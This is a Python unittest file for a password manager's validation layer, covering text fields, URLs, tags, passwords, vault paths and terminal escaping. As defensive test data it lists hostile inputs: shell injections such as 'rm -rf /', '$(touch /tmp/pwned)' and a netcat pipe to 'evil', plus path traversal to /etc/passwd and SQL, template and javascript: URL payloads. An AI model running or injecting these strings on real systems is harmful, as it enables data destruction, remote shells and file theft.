"""Input validation and sanitisation: every field, boundaries, hostile input."""
import os
import unicodedata
import unittest
from unittest import mock

try:
    from helpers import VaultTestCase, pw, read_bytes, secret_of
except ImportError:
    from tests.helpers import VaultTestCase, pw, read_bytes, secret_of

from pwmanager import users, validation
from pwmanager.secure import SecretBytes
from pwmanager.validation import ValidationError


class TextFields(unittest.TestCase):
    def test_name_is_normalised_and_trimmed(self):
        self.assertEqual(validation.validate_name("  GitHub  "), "GitHub")
        self.assertEqual(validation.validate_name("Café"), "Café")  # NFC

    def test_name_rejects_bad_values(self):
        bad = [
            "", "   ", "a\nb", "a\rb", "a\tb", "a\x00b", "a\x1b[31mred", "a\x7fb",
            "evil\u202etxt.exe",   # right-to-left override
            "zero\u200bwidth",     # zero-width space
            "a\u2028b", "a\u2029b",  # line / paragraph separators
            "\ud800",              # lone surrogate
            "x" * 65,
        ]
        for value in bad:
            with self.assertRaises(ValidationError, msg=repr(value)):
                validation.validate_name(value)

    def test_name_boundaries(self):
        self.assertEqual(len(validation.validate_name("x" * 64)), 64)
        with self.assertRaises(ValidationError):
            validation.validate_name("x" * 65)

    def test_joiners_used_by_real_scripts_and_emoji_are_allowed(self):
        self.assertTrue(validation.validate_name("\U0001F469\u200d\U0001F4BB laptop"))

    def test_non_text_types_rejected(self):
        for value in (None, 5, b"bytes", ["a"], {"a": 1}, 1.5, True):
            with self.assertRaises(ValidationError, msg=repr(value)):
                validation.validate_name(value)

    def test_huge_input_rejected_quickly(self):
        with self.assertRaises(ValidationError):
            validation.validate_name("a" * 5_000_000)

    def test_error_message_never_echoes_the_value(self):
        for fn, value in ((validation.validate_name, "TOPSECRET\nvalue"),
                          (validation.validate_url, "https://user:TOPSECRET@x.com"),
                          (validation.validate_tags, ["TOPSECRET value"])):
            with self.assertRaises(ValidationError) as ctx:
                fn(value)
            self.assertNotIn("TOPSECRET", str(ctx.exception))

    def test_username_and_notes(self):
        self.assertEqual(validation.validate_username(""), "")
        self.assertEqual(len(validation.validate_username("u" * 128)), 128)
        with self.assertRaises(ValidationError):
            validation.validate_username("u" * 129)
        with self.assertRaises(ValidationError):
            validation.validate_username("a\nb")
        self.assertEqual(validation.validate_notes("line one\n\tline two"), "line one\n\tline two")
        self.assertEqual(len(validation.validate_notes("n" * 4096)), 4096)
        for bad in ("n" * 4097, "a\rb", "a\x1bb", "a\x00b", "a\u202eb"):
            with self.assertRaises(ValidationError, msg=repr(bad)):
                validation.validate_notes(bad)


class Urls(unittest.TestCase):
    def test_valid(self):
        for url in ("", "https://example.com", "https://example.com/path?q=1#x",
                    "http://localhost:8080/login", "HTTPS://EXAMPLE.COM"):
            self.assertEqual(validation.validate_url(url), url)

    def test_invalid(self):
        bad = [
            "javascript:alert(1)", "data:text/html,<script>", "file:///etc/passwd",
            "ftp://example.com", "example.com", "//example.com", "https://",
            "https://user:pass@example.com", "https://user@example.com",
            "http://exa mple.com", "https://example.com:99999", "https://exa\nmple.com",
            "https://" + "a" * 2100,
        ]
        for url in bad:
            with self.assertRaises(ValidationError, msg=url[:40]):
                validation.validate_url(url)


class Tags(unittest.TestCase):
    def test_valid_normalised_and_deduplicated(self):
        self.assertEqual(validation.validate_tags(["Work", "work", " dev-ops ", "a_b"]),
                         ["work", "dev-ops", "a_b"])
        self.assertEqual(validation.validate_tags(None), [])
        self.assertEqual(validation.validate_tags(()), [])

    def test_invalid(self):
        bad = ["has space", "", "x" * 33, "semi;colon", "$(id)", "a/b", "ta\tb", "n\nl", "   "]
        for tag in bad:
            with self.assertRaises(ValidationError, msg=repr(tag)):
                validation.validate_tags([tag])
        with self.assertRaises(ValidationError):
            validation.validate_tags([str(i) for i in range(11)])
        with self.assertRaises(ValidationError):
            validation.validate_tags("not-a-list")
        with self.assertRaises(ValidationError):
            validation.validate_tags([5])

    def test_surrounding_whitespace_is_trimmed_not_rejected(self):
        self.assertEqual(validation.validate_tags(["tab\t", " nl\n"]), ["tab", "nl"])

    def test_tag_count_boundary(self):
        self.assertEqual(len(validation.validate_tags([str(i) for i in range(10)])), 10)


class Passwords(unittest.TestCase):
    def test_accepts_text_bytes_and_secrets(self):
        for value in ("pässwörd ✓", b"bytes-pass", bytearray(b"ba-pass"), memoryview(b"mv-pass"),
                      SecretBytes(b"sb-pass")):
            with validation.password_secret(value) as s:
                self.assertGreater(len(s), 0)

    def test_rejects(self):
        for value in ("", b"", "a\x00b", "line\nbreak", "tab\there", "del\x7f", "x" * 1025, 123, None, ["a"]):
            with self.assertRaises(ValidationError, msg=repr(value)[:30]):
                validation.password_secret(value)

    def test_boundary(self):
        validation.password_secret("p" * 1024).wipe()
        with self.assertRaises(ValidationError):
            validation.password_secret("p" * 1025)

    def test_result_is_an_independent_copy(self):
        original = bytearray(b"keep-me-intact")
        secret = validation.password_secret(original)
        secret.wipe()
        self.assertEqual(original, bytearray(b"keep-me-intact"))  # caller's buffer untouched


class Numbers(unittest.TestCase):
    def test_length(self):
        self.assertEqual(validation.validate_length(8), 8)
        self.assertEqual(validation.validate_length(128), 128)
        for bad in (7, 129, 0, -1, True, "20", 20.0, None):
            with self.assertRaises(ValidationError, msg=repr(bad)):
                validation.validate_length(bad)


class Paths(VaultTestCase):
    def test_valid_and_normalised(self):
        target = os.path.join(self._tmp.name, "a", "..", "v.pwm")
        self.assertEqual(validation.validate_vault_path(target), os.path.join(self._tmp.name, "v.pwm"))

    def test_home_is_expanded(self):
        self.assertTrue(validation.validate_vault_path("~/x.pwm").startswith(os.path.expanduser("~")))

    def test_rejects(self):
        os.makedirs(os.path.join(self._tmp.name, "adir"))
        bad = ["", "a\x00b", "a\nb.pwm", "a\x1b[31m.pwm", "x" * 5000, "/" + "d" * 300,
               os.path.join(self._tmp.name, "adir"), b"bytes.pwm", None, 5]
        for value in bad:
            with self.assertRaises(ValidationError, msg=repr(value)[:30]):
                validation.validate_vault_path(value)

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_symlink_rejected(self):
        real = os.path.join(self._tmp.name, "real.pwm")
        link = os.path.join(self._tmp.name, "link.pwm")
        open(real, "w").close()
        os.symlink(real, link)
        with self.assertRaises(ValidationError):
            validation.validate_vault_path(link)


class Escaping(unittest.TestCase):
    def test_control_and_bidi_characters_become_visible_escapes(self):
        out = validation.escape_for_terminal("\x1b[31mred\x1b[0m evil\u202etxt \x00 \u2028")
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\u202e", out)
        self.assertNotIn("\x00", out)
        self.assertIn("\\x1b[31mred", out)
        self.assertIn("\\u202e", out)

    def test_plain_text_untouched_and_newlines_optional(self):
        self.assertEqual(validation.escape_for_terminal("Café ✓"), "Café ✓")
        self.assertEqual(validation.escape_for_terminal("a\nb", keep_newlines=True), "a\nb")
        self.assertEqual(validation.escape_for_terminal("a\nb"), "a\\x0ab")


class SessionEnforcesValidation(VaultTestCase):
    """The rules hold at the trust boundary (Session), not just in the CLI."""

    def setUp(self):
        super().setUp()
        self.s = self.make()
        self.s.add_entry("Existing", "u", "pw")
        self.before = read_bytes(self.path)

    def assert_rejected_and_unchanged(self, fn):
        with self.assertRaises((ValidationError, users.EntryError)):
            fn()
        self.assertEqual(read_bytes(self.path), self.before)  # nothing was written
        self.assertEqual([e["name"] for e in self.s.list_entries()], ["Existing"])
        self.assertEqual(secret_of(self.s, "Existing"), "pw")

    def test_add_rejects_each_bad_field(self):
        cases = [
            dict(name="bad\nname", username="u", password="p"),
            dict(name="n", username="bad\x1b", password="p"),
            dict(name="n", username="u", password=""),
            dict(name="n", username="u", password="a\x00b"),
            dict(name="n", username="u", password="p", url="javascript:alert(1)"),
            dict(name="n", username="u", password="p", notes="x" * 5000),
            dict(name="n", username="u", password="p", tags=["bad tag"]),
            dict(name="", username="u", password="p"),
        ]
        for kw in cases:
            self.assert_rejected_and_unchanged(lambda kw=kw: self.s.add_entry(**kw))

    def test_duplicate_names_are_compared_after_normalisation_and_casefold(self):
        self.s.add_entry("Café", "u", "p")
        for dup in ("CAFÉ", "Café", "café"):
            with self.assertRaises(users.EntryError, msg=dup):
                self.s.add_entry(dup, "u", "p")

    def test_update_rejects_bad_values_and_collisions(self):
        self.s.add_entry("Other", "u", "p")
        before = read_bytes(self.path)
        for kw in (dict(name="bad\nname"), dict(url="ftp://x"), dict(tags=["a b"]),
                   dict(password=""), dict(notes="a\x00b"), dict(name="other"), dict(bogus=1), dict()):
            with self.assertRaises((ValidationError, users.EntryError), msg=str(kw)):
                self.s.update_entry("Existing", **kw)
        self.assertEqual(read_bytes(self.path), before)
        self.assertEqual(secret_of(self.s, "Existing"), "pw")

    def test_rename_to_same_name_with_different_case_is_allowed(self):
        self.s.update_entry("Existing", name="EXISTING")
        self.assertEqual(self.s.list_entries()[0]["name"], "EXISTING")

    def test_lookup_references_are_validated(self):
        for ref in ("bad\nref", "", "x" * 65, None, 5):
            with self.assertRaises(ValidationError, msg=repr(ref)):
                self.s.get_entry(ref)
        with self.assertRaises(users.EntryError):
            self.s.get_entry("does-not-exist")

    def test_vault_capacity_limit(self):
        with mock.patch("pwmanager.body.MAX_ENTRIES", 2):
            self.s.add_entry("Second", "u", "p")
            with self.assertRaises(users.EntryError):
                self.s.add_entry("Third", "u", "p")

    def test_caller_buffer_is_not_modified_by_add(self):
        buf = bytearray(b"caller-owned-pass")
        self.s.add_entry("Mine", "u", buf)
        self.assertEqual(buf, bytearray(b"caller-owned-pass"))


class InjectionStringsAreInert(VaultTestCase):
    """Shell metacharacters and path tricks are just text: stored literally,
    never executed, never interpreted as paths."""

    PAYLOADS = ["; rm -rf / #", "$(touch /tmp/pwned)", "`id`", "a && b || c", "| nc evil 4444",
                "../../etc/passwd", "..\\..\\windows\\system32", "%00", "{{7*7}}", "' OR '1'='1"]

    def test_payloads_round_trip_unchanged_and_nothing_is_executed(self):
        s = self.make()
        with mock.patch("subprocess.run", side_effect=AssertionError("subprocess used")), \
                mock.patch("subprocess.Popen", side_effect=AssertionError("subprocess used")), \
                mock.patch("os.system", side_effect=AssertionError("os.system used")):
            for i, payload in enumerate(self.PAYLOADS):
                s.add_entry(f"n{i} {payload}"[:64], payload[:128], payload, notes=payload)
            s.lock()
            s2 = self.unlock()
            for i, payload in enumerate(self.PAYLOADS):
                e = s2.get_entry(f"n{i} {payload}"[:64])
                self.assertEqual(e["notes"], payload)
                with e["password"] as secret:
                    self.assertEqual(secret.reveal_text(), payload)
        self.assertFalse(os.path.exists("/tmp/pwned"))


class UnicodeNormalisationConsistency(unittest.TestCase):
    def test_name_key_matches_across_forms(self):
        a = validation.name_key("Café")
        b = validation.name_key(unicodedata.normalize("NFD", "CAFÉ"))
        self.assertEqual(a, b)


if __name__ == "__main__":
    unittest.main()
